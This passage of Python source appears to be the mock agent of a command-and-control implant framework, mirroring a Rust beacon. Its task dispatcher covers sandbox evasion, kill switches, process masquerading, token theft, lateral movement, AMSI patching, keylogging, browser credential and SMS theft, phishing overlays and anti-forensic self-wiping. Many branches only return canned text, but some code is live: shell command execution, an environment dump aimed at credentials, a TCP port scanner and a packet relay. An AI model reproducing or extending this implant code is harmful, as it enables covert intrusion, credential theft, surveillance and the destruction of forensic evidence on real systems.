            for name in ("virtual_factor", "sandbox_factor", "lab_factor",
                         "developer_factor", "jitter_bonus"):
                if name in args:
                    settings[name] = int(args[name])
            posture = self._posture(args)
            lines = ["posture: the settings were applied"]
            lines.append("posture: silence on a sandbox: {}".format(
                bool(settings.get("silence_on_sandbox", False))))
            lines.append("posture: slow on a sandbox: {}".format(
                bool(settings.get("slow_on_sandbox", True))))
            lines.append("posture: the sleep on this host is multiplied with {}%".format(
                self._posture_factor(posture)))
            return 0, ("\n".join(lines) + "\n").encode(), "", self._posture_meta(posture)
        if kind == "evade.profile":
            profile = self.evade.setdefault("profile", {})
            for name in ("base", "busy_start", "busy_end", "busy_factor",
                         "night_factor", "weekend_factor"):
                if name in args:
                    profile[name] = int(args[name])
            text = ("schedule: base {}s, busy {}-{}, busy {}%, night {}%, weekend {}%\n".format(
                profile.get("base", 60), profile.get("busy_start", 8),
                profile.get("busy_end", 18), profile.get("busy_factor", 60),
                profile.get("night_factor", 180), profile.get("weekend_factor", 150)))
            return 0, text.encode(), "", {"schedule": dict(profile), "schedule_factor": 60}
        if kind == "evade.shape":
            shaping = self.evade.setdefault("shaping", {})
            if args.get("mode"):
                shaping["mode"] = str(args["mode"])
            for name in ("size", "pad_every"):
                if name in args:
                    shaping[name] = int(args[name])
            if "reorder" in args:
                shaping["reorder"] = bool(args["reorder"])
            text = "shaping: mode {}, size {}, a padding frame every {}, reorder {}\n".format(
                shaping.get("mode", "off"), shaping.get("size", 1024),
                shaping.get("pad_every", 0), shaping.get("reorder", False))
            return 0, text.encode(), "", {"shaping": dict(shaping)}
        if kind == "evade.killswitch":
            switch = self.evade.setdefault("killswitch", {})
            if args.get("clear"):
                switch.clear()
                switch["armed"] = False
                switch["triggers"] = []
                text = "killswitch: it is disarmed\n"
            else:
                triggers = []
                for name in ("file", "registry", "at", "uptime", "marker"):
                    if args.get(name):
                        triggers.append({"kind": name, "value": args[name]})
                if not triggers:
                    return 1, b"", ("evade.killswitch needs one of args.file, args.registry, "
                                    "args.at, args.uptime or args.marker"), {}
                switch["armed"] = True
                switch["triggers"] = triggers
                switch["note"] = str(args.get("note", "") or "")
                text = "killswitch: it is armed\n"
                for trigger in triggers:
                    text += "killswitch: it fires when the {} {} appears\n".format(
                        trigger["kind"], trigger["value"])
            return 0, text.encode(), "", {"killswitch": dict(switch)}
        if kind == "hygiene.memory":
            text = ("memory: the key material lives in guards that wipe themselves\n"
                    "memory: the pre-shared key and the session keys\n"
                    "memory: the output of a task is wiped after it was sent\n")
            return 0, text.encode(), "", {"hygiene_wiped": 3, "hygiene_bytes": 4096}
        if kind == "hygiene.process":
            lines = []
            if args.get("copy"):
                lines.append("the implant was copied to {}".format(args["copy"]))
            if args.get("name"):
                lines.append("the process reports the name {}".format(args["name"]))
            if args.get("cwd"):
                lines.append("the working directory is now {}".format(args["cwd"]))
            if args.get("clean_env"):
                lines.append("the environment lost 1 variable that named the tool")
            if args.get("ppid"):
                lines.append("the process claims the parent {} now".format(args["ppid"]))
            if not lines:
                lines.append("nothing was changed: the task named no step")
            return 0, ("\n".join(lines) + "\n").encode(), "", {"hygiene_process": True}
        return 2, b"", f"unsupported evasion task {kind}", {}

    def _execute(self, task: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """Run one task, returning (code, stdout, stderr, meta).

        `meta` mirrors the Rust beacon's extra RESULT fields, so chunked
        transfers behave identically against the test double.
        """
        kind = str(task.get("kind", ""))
        args = task.get("args") or {}
        if kind == "creds":
            return self._creds(args)
        if kind == "token":
            mode = str(args.get("mode", "list") or "list")
            if mode == "list":
                return self._tokens(args)
            if mode in ("impersonate", "become"):
                pid = int(args.get("pid", 0) or 0)
                if not pid:
                    return 1, b"", "token: the mode needs the pid of the process", {}
                account = "CORP\\alice" if pid == 1180 else "NT AUTHORITY\\SYSTEM"
                # "become" keeps the identity until the operator restores
                # it; a one-shot impersonation ends with the next task.
                self.impersonation = "" if mode == "impersonate" else account
                return 0, f"the implant is now {account}\n".encode(), "", {
                    "identity": account,
                    "identity_session": 1,
                    "identity_one_shot": mode == "impersonate",
                }
            if mode == "restore":
                self.impersonation = ""
                return 0, b"the implant is itself again\n", "", {"identity": ""}
            return 1, b"", f"token: unknown mode {mode}", {}
        if kind == "privesc":
            return self._escalate(args)
        if kind in ("wmi.exec", "smb.exec", "winrm.exec", "dcom.exec",
                    "ldap.query", "ssh.exec"):
            return self._remote(kind, args)
        if kind == "shell" and self.execute_shell:
            cmd = str(args.get("cmd", ""))
            try:
                proc = subprocess.run(
                    cmd,
                    shell=True,
                    capture_output=True,
                    timeout=30,
                    text=False,
                )
                return proc.returncode, proc.stdout + proc.stderr, "", {}
            except subprocess.SubprocessError as exc:
                return 1, b"", f"exec failed: {exc}", {}
        if kind == "sysinfo":
            report = "\n".join(f"{k}: {v}" for k, v in sorted(self.meta.items()))
            return 0, report.encode(), "", {}
        if kind == "recon":
            # Mirrors the Rust beacon's recon report: the host facts, the
            # environment findings and the domain edges, in that order.
            report = "\n".join(f"{k}: {v}" for k, v in sorted(self.meta.items()))
            profile = str(args.get("profile", "") or "")
            checks = args.get("checks")
            if isinstance(checks, str):
                checks = [checks]
            elif not isinstance(checks, (list, tuple)):
                checks = []
            checks = [str(c) for c in checks]
            if not profile and not checks:
                lines = [
                    report,
                    "environment: nothing unusual",
                    "domain    : (not in a domain)",
                    "edges     : none",
                ]
                return 0, ("\n".join(lines) + "\n").encode(), "", {}
            # With a profile the task runs the bundle and answers with the
            # findings of the bundle.
            try:
                bundle = recon_runtime.run(profile, checks)
            except ValueError as exc:
                return 1, b"", str(exc), {}
            return (0, recon_runtime.text(bundle).encode(), "",
                    {"recon": bundle, "recon_total": len(bundle["findings"])})
        if kind == "recon.suggest":
            # The findings may travel with the task, or the implant collects
            # them now.
            findings = args.get("findings")
            if not isinstance(findings, (list, tuple)):
                findings = []
            findings = [f for f in findings if isinstance(f, dict)]
            if not findings:
                try:
                    bundle = recon_runtime.run(str(args.get("profile", "host")))
                except ValueError as exc:
                    return 1, b"", str(exc), {}
                findings = bundle["findings"]
            items = recon_runtime.suggest(findings)
            return (0, recon_runtime.suggestions_text(items).encode(), "",
                    {"suggestions": {"suggestions": items, "total": len(items)}})
        if kind == "domain.map":
            # The path from the identity of the agent to the target.
            target = str(args.get("target", "") or "")
            found = recon_runtime.domain_paths(
                recon_runtime.DOMAIN_EDGES, recon_runtime.DOMAIN_ME,
                target, recon_runtime.DOMAIN_CONTROLLER)
            paths = []
            for steps in found:
                paths.append({
                    "text": recon_runtime.path_text(steps),
                    "steps": steps,
                })
            report = recon_runtime.domain_report(
                recon_runtime.DOMAIN_EDGES, recon_runtime.DOMAIN_ME,
                target, recon_runtime.DOMAIN_CONTROLLER)
            return 0, report.encode(), "", {"domain_map": paths,
                                            "domain_paths": len(paths)}
        if kind in ("exit", "kill"):
            # The exit takes the persistence entries with it: the last word
            # of the operator leaves the target the way it was found, and
            # the empty record travels with the result so the server does
            # not keep a lie.
            self.persist = []
            self._stop.set()
            return 0, b"bye\n", "", {"persist": [], "persist_total": 0, "persist_broken": 0}
        if kind in ("download", "cat"):
            return self._download(args)
        if kind == "upload":
            return self._upload(args)
        if kind == "tunnel":
            return self._tunnel(args)
        if kind in ("ext", "bof"):
            return self._module(args)
        if kind == "inject":
            return self._inject(args)
        if kind == "triage":
            # Mirrors the implant: one file, hashed and sampled; a
            # directory is refused with the same words.  (hashlib is
            # imported here, not only in the hash branch below: a
            # function-local import anywhere in _execute would make
            # the name local throughout, and the digest would raise
            # UnboundLocalError before the branch ever ran.)
            import hashlib
            path = str(args.get("path", ""))
            if os.path.isdir(path):
                return 1, b"", f"triage {path}: it is a directory", {}
            try:
                size = os.path.getsize(path)
            except OSError as exc:
                return 1, b"", f"triage {path}: {exc}", {}
            if size > 64 * 1024 * 1024:
                return 1, b"", f"triage {path}: the file is too large to hash", {}
            with open(path, "rb") as fh:
                data = fh.read()
            digest = hashlib.sha256(data).hexdigest()
            magic = "PE" if data[:2] == b"MZ" else (
                "ELF" if data[:4] == b"\x7fELF" else "unknown")
            sample = data[: 1024 * 1024]
            counts: Dict[int, int] = {}
            for byte in sample:
                counts[byte] = counts.get(byte, 0) + 1
            entropy = 0.0
            if sample:
                import math
                for count in counts.values():
                    p = count / len(sample)
                    entropy -= p * math.log2(p)
            strings = 0
            run = 0
            for byte in sample:
                if 32 <= byte < 127:
                    run += 1
                else:
                    if run >= 4:
                        strings += 1
                    run = 0
            if run >= 4:
                strings += 1
            report = (f"path: {path}\nsize: {len(data)}\nsha256: {digest}\n"
                      f"magic: {magic}\nentropy: {entropy:.2f}\nstrings: {strings}\n")
            if entropy > 7.2:
                report += "note: high entropy: packed or encrypted\n"
            return 0, report.encode(), "", {}
        if kind == "find":
            root = str(args.get("path", "."))
            name = str(args.get("name", "")).lower()
            hits = []
            for base, _dirs, files in os.walk(root):
                for entry in files:
                    if not name or name in entry.lower():
                        hits.append(os.path.join(base, entry))
                    if len(hits) >= 50:
                        break
                if len(hits) >= 50:
                    break
            report = f"scanned files, {len(hits)} hits\n" + "\n".join(hits)
            return 0, report.encode(), "", {}
        if kind == "registry":
            hive = str(args.get("hive", "HKLM"))
            key = str(args.get("key", ""))
            return 0, f"mock agent: the registry {hive}\\{key} would be read\n".encode(), "", {}
        if kind == "keylog.file":
            path = str(args.get("path", ""))
            return 0, f"mock agent: the key logger writes to {path}\n".encode(), "", {}
        if kind == "tail":
            path = str(args.get("path", ""))
            try:
                with open(path, "r", errors="replace") as fh:
                    lines = fh.read().splitlines()
            except OSError as exc:
                return 1, b"", f"tail {path}: {exc}", {}
            count = int(args.get("lines", 20) or 20)
            kept = lines[-count:] if count > 0 else []
            return 0, ("\n".join(kept) + "\n").encode(), "", {}
        if kind == "hash":
            import hashlib
            path = str(args.get("path", ""))
            try:
                with open(path, "rb") as fh:
                    data = fh.read()
            except OSError as exc:
                return 1, b"", f"hash {path}: {exc}", {}
            digest = hashlib.sha256(data).hexdigest()
            return 0, f"sha256 {digest} {len(data)} {path}\n".encode(), "", {}
        if kind == "process.token":
            pid = int(args.get("pid", 0) or 0)
            return 0, f"mock agent: the token of process {pid} would be stolen\n".encode(), "", {}
        if kind == "proc.kill":
            pid = int(args.get("pid", 0) or 0)
            name = str(args.get("name", ""))
            return 0, f"mock agent: the process {pid or name} would be terminated\n".encode(), "", {}
        if kind in ("persist", "unpersist", "persist.list", "persist.verify",
                    "persist.migrate", "persist.health"):
            return self._persistence(kind, args)
        if kind == "update":
            path = str(args.get("path", ""))
            return 0, f"mock agent: the implant would be replaced with {path}\n".encode(), "", {}
        if kind == "netinfo":
            report = "source: mock\ninterfaces:\n  lo 127.0.0.1\n"
            return 0, report.encode(), "", {}
        if kind == "env":
            # The environment of the implant: the paths and the credentials
            # the operator is looking for.
            needle = str(args.get("filter", "") or "").lower()
            rows = []
            for key, value in sorted(os.environ.items()):
                if needle and needle not in key.lower():
                    continue
                rows.append(f"{key}={value}")
            report = "\n".join(rows) + ("\n" if rows else "")
            return 0, report.encode(), "", {"count": len(rows)}
        if kind == "resolve":
            host = str(args.get("host", ""))
            if not host:
                return 1, b"", "resolve requires args.host", {}
            try:
                infos = socket.getaddrinfo(host, None)
            except OSError as exc:
                return 1, b"", f"resolve {host}: {exc}", {}
            seen: List[str] = []
            for info in infos:
                address = info[4][0]
                if address not in seen:
                    seen.append(address)
            report = "\n".join(seen) + ("\n" if seen else "")
            return 0, report.encode(), "", {"count": len(seen)}
        if kind == "touch":
            path = str(args.get("path", ""))
            if not path:
                return 1, b"", "touch requires args.path", {}
            existed = os.path.exists(path)
            try:
                with open(path, "ab"):
                    pass
                os.utime(path, None)
                size = os.path.getsize(path)
            except OSError as exc:
                return 1, b"", f"touch {path}: {exc}", {}
            verb = "touched" if existed else "created"
            return 0, f"{verb} {path} ({size} bytes)\n".encode(), "", {"size": size}
        if kind == "scan":
            # A plain TCP connect: the hosts that answer are reported.
            target = str(args.get("host", ""))
            if not target:
                return 1, b"", "scan requires args.host", {}
            timeout = float(args.get("timeout_ms", 800) or 800) / 1000.0
            max_hosts = int(args.get("max_hosts", 256) or 256)
            hosts = _expand_scan_target(target, max_hosts)
            if not hosts:
                return 1, b"", f"scan {target}: bad target", {}
            ports = _parse_scan_ports(str(args.get("ports", "22,80,443") or ""))
            if not ports:
                return 1, b"", "scan: no ports", {}
            open_ports: List[str] = []
            probes = 0
            for host in hosts:
                for port in ports:
                    probes += 1
                    try:
                        with socket.create_connection((host, port), timeout=timeout):
                            open_ports.append(f"{host}:{port} open")
                    except OSError:
                        pass
            report = "\n".join(open_ports)
            if report:
                report += "\n"
            report += (f"{len(open_ports)} open of {probes} probes "
                       f"({len(hosts)} hosts x {len(ports)} ports)\n")
            return 0, report.encode(), "", {"open": len(open_ports),
                                            "probes": probes}
        if kind in ("ui.screen", "ui.tap", "ui.text", "ui.scroll", "ui.global",
                    "ui.events"):
            return self._window(kind, args)
        if kind in ("gps.locate", "wifi.dump", "bluetooth.scan", "contacts.dump",
                    "sms.dump", "call.logs", "emulator.detect", "sms.watch",
                    "clipboard.sniff", "notifications.watch", "media.mic", "media.camera", "live.screen",
                    "ui.stream", "phish.overlay", "app.dump", "anti.forensic",
                    "evade.suicide"):
            return self._senses(kind, args)
        if kind in ("window.list", "clipboard.watch", "screen.stream",
                    "wifi.profiles", "browser.creds", "browser.cookies", "av.survey",
                    "usb.history", "proc.memory"):
            return self._desktop_senses(kind, args)
        if kind in ("wipe.survey", "wipe.run", "wipe.verify", "wipe.self",
                    "forensics.report", "forensics.timeline", "decommission",
                    "wipe.deadman"):
            return self._forensics(kind, args)
        if kind == "hunt.scan":
            return self._hunt(kind, args)
        if kind in ("canary.plant", "canary.check"):
            return self._canary(kind, args)
        if kind == "baseline.look":
            return self._baseline(args)
        if kind in ("evade.report", "evade.posture", "evade.profile", "evade.shape",
                    "evade.killswitch", "hygiene.memory", "hygiene.process",
                    "host.guide"):
            return self._evasion(kind, args)
        if kind == "vpn":
            return self._vpn(args)
        if kind == "evasion.amsi":
            # The desktop beacon patches AmsiScanBuffer on Windows and
            # reports not-applicable elsewhere; the fake host is the
            # elsewhere.
            return 0, b"wipe.evasion.amsi: not applicable on this platform\n", "", {}
        if kind == "evasion.etw":
            # Shape only: the real beacon locates NtTraceControl and
            # patches nothing.
            return 0, b"wipe.evasion.etw: ETW control interface located\n", "", {}
        if kind == "adcs.status":
            report = ("ADCS ESC1-ESC11 detection available.\n"
                      "Use adcs.scan with args.ldap_url (e.g. ldap://dc.corp.local:389).\n"
                      "ESC classes: ESC1 Any Purpose+Enrollment, ESC2 Client Auth+No Approval,\n"
                      "ESC3 Client Auth+SAN+Enrollment, ESC4 Any Purpose+Enrollment,\n"
                      "ESC5 Enrollment Agent+Client Auth, ESC6 Approval Required,\n"
                      "ESC7 SAN Editable+Enrollment, ESC8 Web Enrollment,\n"
                      "ESC9 Cert Request Agent+Client Auth, ESC10 Any Purpose+No Security,\n"
                      "ESC11 Enrollment Agent+Any Purpose.\n")
            return 0, report.encode(), "", {}
        if kind == "adcs.scan":
            url = str(args.get("ldap_url", "ldap://dc.corp.local:389"))
            return 0, f"mock agent: an ADCS ESC1-ESC11 scan of {url} would run here\n".encode(), "", {}
        if kind == "ai.suggest":
            return 0, b"mock agent: local rule-based suggestions would be drawn from the host picture (sysinfo, processes, network, credentials)\n", "", {}
        if kind == "ai.analyze":
            endpoint = str(args.get("endpoint", ""))
            via = f" via {endpoint}" if endpoint else " (no endpoint: local rules)"
            masked = str(args.get("mask_creds", "true"))
            return 0, f"mock agent: analysis{via}; credentials masked={masked}\n".encode(), "", {}
        if kind == "p2p":
            action = str(args.get("action", "connect") or "connect")
            host = str(args.get("host", "") or "")
            port = int(args.get("port", 0) or 0)
            where = "{}:{}".format(host, port) if host else "0.0.0.0:{}".format(port)
            if action == "listen":
                return 0, f"mock agent: a peer listener would bind {where}\n".encode(), "", {}
            return 0, f"mock agent: the implant would dial the peer at {where}\n".encode(), "", {}
        return 0, f"mock agent cannot run {kind!r}\n".encode(), "", {}

    def _forensics(self, kind: str, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The zero-footprint wipe of the fake host.

        The mock is not a host, so it answers with the shape of the
        answer: the same lines the implants send, so the console and the
        tests see one shape everywhere.  A limit that the real implant
        cannot reach says so here too, because a test that reads the
        mock has to know what a real host would answer.
        """
        lines: List[str] = []
        meta: Dict[str, Any] = {}
        dry = bool(args.get("dry_run", False))
        if kind == "wipe.survey":
            lines = [
                "wipe.survey: 4 artefacts are on this host, 20480 bytes",
                "  implant.state          directory      12288  /home/operator/.umbra",
                "  implant.journal        file              512  /home/operator/.umbra/journal.state",
                "  implant.binary         self                0  the binary of the implant",
                "  limit.mft              limit                0  the master file table of windows",
                "wipe.survey: 1 of them are out of the reach of a process of a user",
                "  limit.mft              the master file table of windows is not reachable",
            ]
            meta = {"wipe_artifacts": 4, "wipe_bytes": 20480}
        elif kind == "wipe.run":
            lines = [
                f"wipe.run: 2 artefacts removed, 12800 bytes, 0 failures"
                f"{' (dry run)' if dry else ''}",
                "  implant.state: removed /home/operator/.umbra",
                "  implant.journal: removed /home/operator/.umbra/journal.state",
                "wipe.run: 1 artefacts of the engagement are still on this host",
                "  implant.binary the binary of the implant",
            ]
            meta = {"wipe_removed": 2, "wipe_bytes": 12800, "wipe_failed": 0,
                    "wipe_left": 1, "wipe_dry_run": dry}
        elif kind == "wipe.verify":
            lines = [
                "wipe.verify: 2 artefacts are still on this host, 1 of them are out of reach",
                "  implant.binary         self      the binary of the implant",
                "  limit.mft              the master file table of windows is not reachable",
                "wipe.verify: the host carries nothing that the implant can remove",
            ]
            meta = {"wipe_left": 1, "wipe_limits": 1}
        elif kind == "wipe.self":
            lines = [
                "wipe.self: the state of the implant was removed (12288 bytes)",
                "wipe.self: the binary is removed a moment after the implant ends",
                "wipe.self: the binary is /home/operator/.local/bin/umbra",
                "wipe.self: the implant leaves the machine (agent web-01)",
            ]
            meta = {"wipe_removed": 2, "wipe_bytes": 12288}
        elif kind == "forensics.report":
            lines = [
                "wipe.survey: 4 artefacts are on this host, 20480 bytes",
                "  implant.state          directory      12288  /home/operator/.umbra",
                "  implant.journal        file              512  /home/operator/.umbra/journal.state",
                "  implant.binary         self                0  the binary of the implant",
                "  limit.mft              limit                0  the master file table of windows",
                "forensics.report: the persistence of the implant",
                "  cron                   installed  /etc/cron.d/umbra",
                "forensics.report: 1 persistence entries are installed",
                "forensics.report: the process of the implant",
                "  pid 4242 | /home/operator/.local/bin/umbra | agent web-01",
                "forensics.report: the journal holds 3 entries (512 bytes)",
            ]
            meta = {"forensics_artifacts": 4, "forensics_bytes": 20480,
                    "forensics_persist": 1, "forensics_journal": 3,
                    "forensics_pid": 4242}
        elif kind == "forensics.timeline":
            lines = [
                "forensics.timeline: 3 entries in the journal of the engagement",
                "forensics.timeline: the journal is on",
                "  2026-01-02T10:00:00Z  handshake              the session with the server is open",
                "  2026-01-02T10:05:00Z  task                  sysinfo",
                "  2026-01-02T10:06:00Z  task                  persist",
            ]
            meta = {"forensics_entries": 3}
        elif kind == "wipe.deadman":
            minutes = int(args.get("minutes", 0) or 0)
            if minutes <= 0:
                lines = ["wipe.deadman: the dead man's switch is disarmed"]
                meta = {"wipe_deadman": 0}
            else:
                lines = [
                    "wipe.deadman: the implant ends itself if the operator does not "
                    f"check in for {minutes} minutes",
                ]
                meta = {"wipe_deadman": minutes}
        elif kind == "decommission":
            lines = [
                "decommission: the watchers were stopped",
                "decommission: the persistence entries were taken away",
                "wipe.run: 2 artefacts removed, 12800 bytes, 0 failures",
                "  implant.state: removed /home/operator/.umbra",
                "  implant.journal: removed /home/operator/.umbra/journal.state",
                "wipe.self: the state of the implant was removed (12288 bytes)",
                "wipe.self: the binary is removed a moment after the implant ends",
                "wipe.verify: 1 artefacts are still on this host, 1 of them are out of reach",
                "  implant.binary         self      the binary of the implant",
            ]
            meta = {"wipe_removed": 2, "wipe_bytes": 25088, "wipe_failed": 0,
                    "wipe_left": 1, "wipe_limits": 1}
        report = ("\n".join(lines) + "\n").encode()
        # The attestation: the report is signed with the key of the agent,
        # the way the implants sign it, so the server can check it.
        meta["attest"] = crypto.attest(self.psk, report).hex()
        return 0, report, "", meta

    def _hunt(self, kind: str, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The hunt on the fake host.

        The mock is not a host, so it answers with the shape of the
        answer: the same lines the implants send, so the console and the
        tests see one shape everywhere.  A kind that does not apply to a
        platform says so here too, because a test that reads the mock
        has to know what a real host would answer.
        """
        items = args.get("indicators") or []
        if not isinstance(items, list) or not items:
            return 1, b"", "hunt.scan: the hunt has no indicators", {}
        lines: List[str] = []
        found = 0
        skipped: List[Dict[str, str]] = []
        for entry in items:
            if not isinstance(entry, dict):
                continue
            indicator_id = str(entry.get("id", "") or "")
            indicator_kind = str(entry.get("kind", "") or "").lower()
            value = str(entry.get("value", "") or "")
            label = str(entry.get("label", "") or "")
            suffix = f" ({label})" if label else ""
            if indicator_kind == "path":
                if value.endswith(".onion") or value.startswith("/opt/loader"):
                    found += 1
                    lines.append(f"  {indicator_kind:<10} {value:<40} /home/operator/.cache/loader.bin{suffix}")
                    lines.append("             the path is a file of this host, 40960 bytes")
                else:
                    lines.append(f"  {indicator_kind:<10} {value:<40} not found")
            elif indicator_kind == "process":
                if value in ("svchost", "cron"):
                    found += 1
                    lines.append(f"  {indicator_kind:<10} {value:<40} pid 812 ({value}){suffix}")
                    lines.append(f"             the process {value} is running on this host")
                else:
                    lines.append(f"  {indicator_kind:<10} {value:<40} not found")
            elif indicator_kind == "hash":
                found += 1
                lines.append(f"  {indicator_kind:<10} {value:<40} /tmp/.cache/payload.bin{suffix}")
                lines.append("             the file carries the hash, 20480 bytes")
            else:
                skipped.append({
                    "id": indicator_id,
                    "why": f"the kind {indicator_kind!r} is not one this implant knows",
                })
                lines.append(f"  skipped    {indicator_id:<10} the kind "
                             f"{indicator_kind!r} is not one this implant knows")
        lines.insert(0, f"hunt.scan: {len(items)} indicators, {found} found on this host")
        lines.append("hunt.scan: 128 files visited, 12 hashed, 20480 bytes read")
        report = ("\n".join(lines) + "\n").encode()
        meta: Dict[str, Any] = {
            "hunt_found": found,
            "hunt_visited": 128,
            "hunt_hashed": 12,
            "hunt_bytes": 20480,
        }
        if skipped:
            meta["hunt_skipped"] = skipped
        # The attestation: the report of the hunt is signed with the key of
        # the agent, the way the implants sign it, so the server can check
        # it and the operator can put it into an evidence file.
        meta["attest"] = crypto.attest(self.psk, report).hex()
        return 0, report, "", meta

    def _canary(self, kind: str, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The tripwires on the fake host.

        The file of a canary is a real file with a real secret in it,
        and the facts of it are kept next to it: the fake agent is the
        only one that knows what it wrote.  A test that wants to see
        what happens when somebody else was on the machine touches the
        file, and the check says so.
        """
        if kind == "canary.plant":
            canary_id = str(args.get("id", "") or "")
            token = str(args.get("token", "") or "")
            label = str(args.get("label", "") or "")
            if not canary_id or not token:
                return 1, b"", "canary.plant: the canary has no id or no token", {}
            path = os.path.join(self.canary_dir, f"{canary_id}.dat")
            data = token.encode()
            try:
                with open(path, "wb") as handle:
                    handle.write(data)
            except OSError as exc:
                return 1, b"", f"canary.plant: {path}: {exc}", {}
            self.canaries[canary_id] = {
                "id": canary_id,
                "path": path,
                "size": len(data),
                "mtime": os.path.getmtime(path),
                "sha256": hashlib.sha256(data).hexdigest(),
            }
            facts = self.canaries[canary_id]
            lines = [f"canary.plant: {canary_id} is planted"]
            if label:
                lines.append(f"  the label is {label}")
            lines.append(f"  the file is {path}")
            lines.append(f"  {facts['size']} bytes, written at "
                         f"{int(facts['mtime'])}, digest {facts['sha256']}")
            report = ("\n".join(lines) + "\n").encode()
            meta: Dict[str, Any] = {
                "canary_planted": 1,
                "canary_id": canary_id,
                "canary_path": path,
            }
            meta["attest"] = crypto.attest(self.psk, report).hex()
            return 0, report, "", meta

        # The look: the states of the canaries travel in the metadata of
        # the answer, so the ledger of the server and the answer the
        # operator reads cannot disagree.
        items = args.get("canaries") or []
        if not isinstance(items, list) or not items:
            return 1, b"", "canary.check: no canary was named", {}
        wanted: List[str] = []
        for item in items:
            if not isinstance(item, dict):
                continue
            canary_id = str(item.get("id", "") or "").strip()
            if canary_id and canary_id not in wanted:
                wanted.append(canary_id)
        verdicts: List[str] = []
        lines = []
        touched = 0
        for canary_id in wanted:
            state, note = self._canary_state(canary_id)
            if state in ("changed", "missing"):
                touched += 1
            verdicts.append(f"{canary_id}={state}:{note}")
            lines.append(f"  {canary_id:<10} {state:<8} {note}")
        report = ("\n".join([
            f"canary.check: {len(wanted)} canaries looked at, {touched} of them "
            f"are not as they were",
        ] + lines) + "\n").encode()
        meta = {
            "canary_states": ";".join(verdicts),
            "canary_checked": len(wanted),
            "canary_touched": touched,
        }
        meta["attest"] = crypto.attest(self.psk, report).hex()
        return 0, report, "", meta

    def _baseline(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The look at the paths the team watches on the fake host.

        The mock is not a host, so it reads the paths from the disk of
        the sandbox, the way the test that wants to see the drift can
        watch a real file.
        """
        items = args.get("paths")
        wanted: List[str] = []
        if isinstance(items, (list, tuple)):
            for item in items:
                path = str(item or "").strip()
                if path and path not in wanted:
                    wanted.append(path)
        elif isinstance(items, str):
            for line in items.splitlines():
                path = line.strip()
                if path and path not in wanted:
                    wanted.append(path)
        if not wanted:
            return 1, b"", "baseline.look: no path was named", {}
        snaps: List[Dict[str, Any]] = []
        lines: List[str] = []
        gone = 0
        for path in sorted(wanted):
            snap = self._baseline_snap(path)
            if snap["exists"]:
                lines.append(f"  {path:<48} present")
                lines.append(f"    {snap['size']} bytes, digest {snap['sha256']}")
            else:
                gone += 1
                lines.append(f"  {path:<48} missing")
                lines.append("    the file is gone")
            snaps.append(snap)
        report = ("\n".join([
            f"baseline.look: {len(snaps)} paths looked at, {gone} of them "
            f"are gone",
        ] + lines) + "\n").encode()
        meta = {
            "baseline_snaps": json.dumps(snaps),
            "baseline_looked": len(snaps),
            "baseline_missing": gone,
        }
        meta["attest"] = crypto.attest(self.psk, report).hex()
        return 0, report, "", meta

    def _baseline_snap(self, path: str) -> Dict[str, Any]:
        """One look at one path, from the disk of the sandbox."""
        if not os.path.exists(path):
            return {
                "path": path,
                "size": 0,
                "mtime": 0,
                "sha256": "",
                "exists": False,
            }
        try:
            with open(path, "rb") as handle:
                data = handle.read()
        except OSError:
            return {
                "path": path,
                "size": os.path.getsize(path),
                "mtime": int(os.path.getmtime(path)),
                "sha256": "",
                "exists": False,
            }
        return {
            "path": path,
            "size": len(data),
            "mtime": int(os.path.getmtime(path)),
            "sha256": hashlib.sha256(data).hexdigest(),
            "exists": True,
        }

    def _canary_state(self, canary_id: str) -> Tuple[str, str]:
        """The state of one canary of the fake host."""
        facts = self.canaries.get(canary_id)
        if facts is None:
            return "missing", "the implant does not know this canary"
        path = str(facts.get("path", ""))
        if not os.path.exists(path):
            return "missing", "the file of the canary is gone"
        try:
            with open(path, "rb") as handle:
                data = handle.read()
        except OSError:
            return "missing", "the file of the canary could not be read"
        if len(data) != int(facts.get("size", 0)):
            return "changed", f"the file of the canary is {len(data)} bytes now"
        if hashlib.sha256(data).hexdigest() != str(facts.get("sha256", "")):
            return "changed", "the file of the canary was touched"
        mtime = os.path.getmtime(path)
        if int(mtime) != int(facts.get("mtime", 0)):
            return "intact", (f"the file is as it was planted but it was "
                              f"written again at {int(mtime)}")
        return "intact", "the file is as it was planted"

    # -- the layer-3 tunnel (mirrors implant/rust/src/vpn.rs) --------------
    def _vpn(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """Join the layer-3 tunnel, the way the Rust beacon does."""
        action = str(args.get("action", "start") or "start")
        if action == "relay":
            # The relay carries the packets of a peer that can only be
            # reached through this agent.  The keys of the session stay
            # between the peer and the server.
            listen = str(args.get("listen", "") or "127.0.0.1:0")
            host, _, port = listen.rpartition(":")
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.bind((host or "127.0.0.1", int(port or 0)))
            sock.settimeout(0.2)
            bound = sock.getsockname()
            address = f"{bound[0]}:{bound[1]}"
            threading.Thread(target=self._vpn_relay, args=(sock, address),
                             daemon=True).start()
            return 0, f"vpn relay on {address}\n".encode(), "", {"listen": address}
        if action != "start":
            # The Rust beacon reports any other action back as asked
            # and keeps whatever threads it already spawned.
            return 0, f"vpn {action}\n".encode(), "", {}
        server = str(args.get("addr", "") or "")
        if not server:
            server = self.vpn_addr
        peer = vpn_transport.VpnPeer(server, self.psk, self.agent_id)
        try:
            address = peer.join()
        except Exception as exc:  # noqa: BLE001 - the task reports the error
            return 1, b"", f"vpn: {exc}", {}
        self.vpn_peer = peer
        return 0, f"vpn tunnel joined as {address}\n".encode(), "", {"address": address}

    def _vpn_relay(self, sock: socket.socket, address: str) -> None:
        """Hand the datagrams of the peer to the server and back."""
        upstream = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        upstream.bind(("127.0.0.1", 0))
        upstream.settimeout(0.2)
        host, _, port = self.server.vpn.address().rpartition(":")
        target = (host, int(port or 0))
        client: Optional[Tuple[str, int]] = None
        while not self._stop.is_set():
            try:
                data, addr = sock.recvfrom(4096)
                client = addr
                upstream.sendto(data, target)
            except (socket.timeout, OSError):
                pass
            try:
                data, _ = upstream.recvfrom(4096)
                if client is not None:
                    sock.sendto(data, client)
            except (socket.timeout, OSError):
                pass

    # -- pivoting (mirrors implant/rust/src/tunnel.rs) --------------------
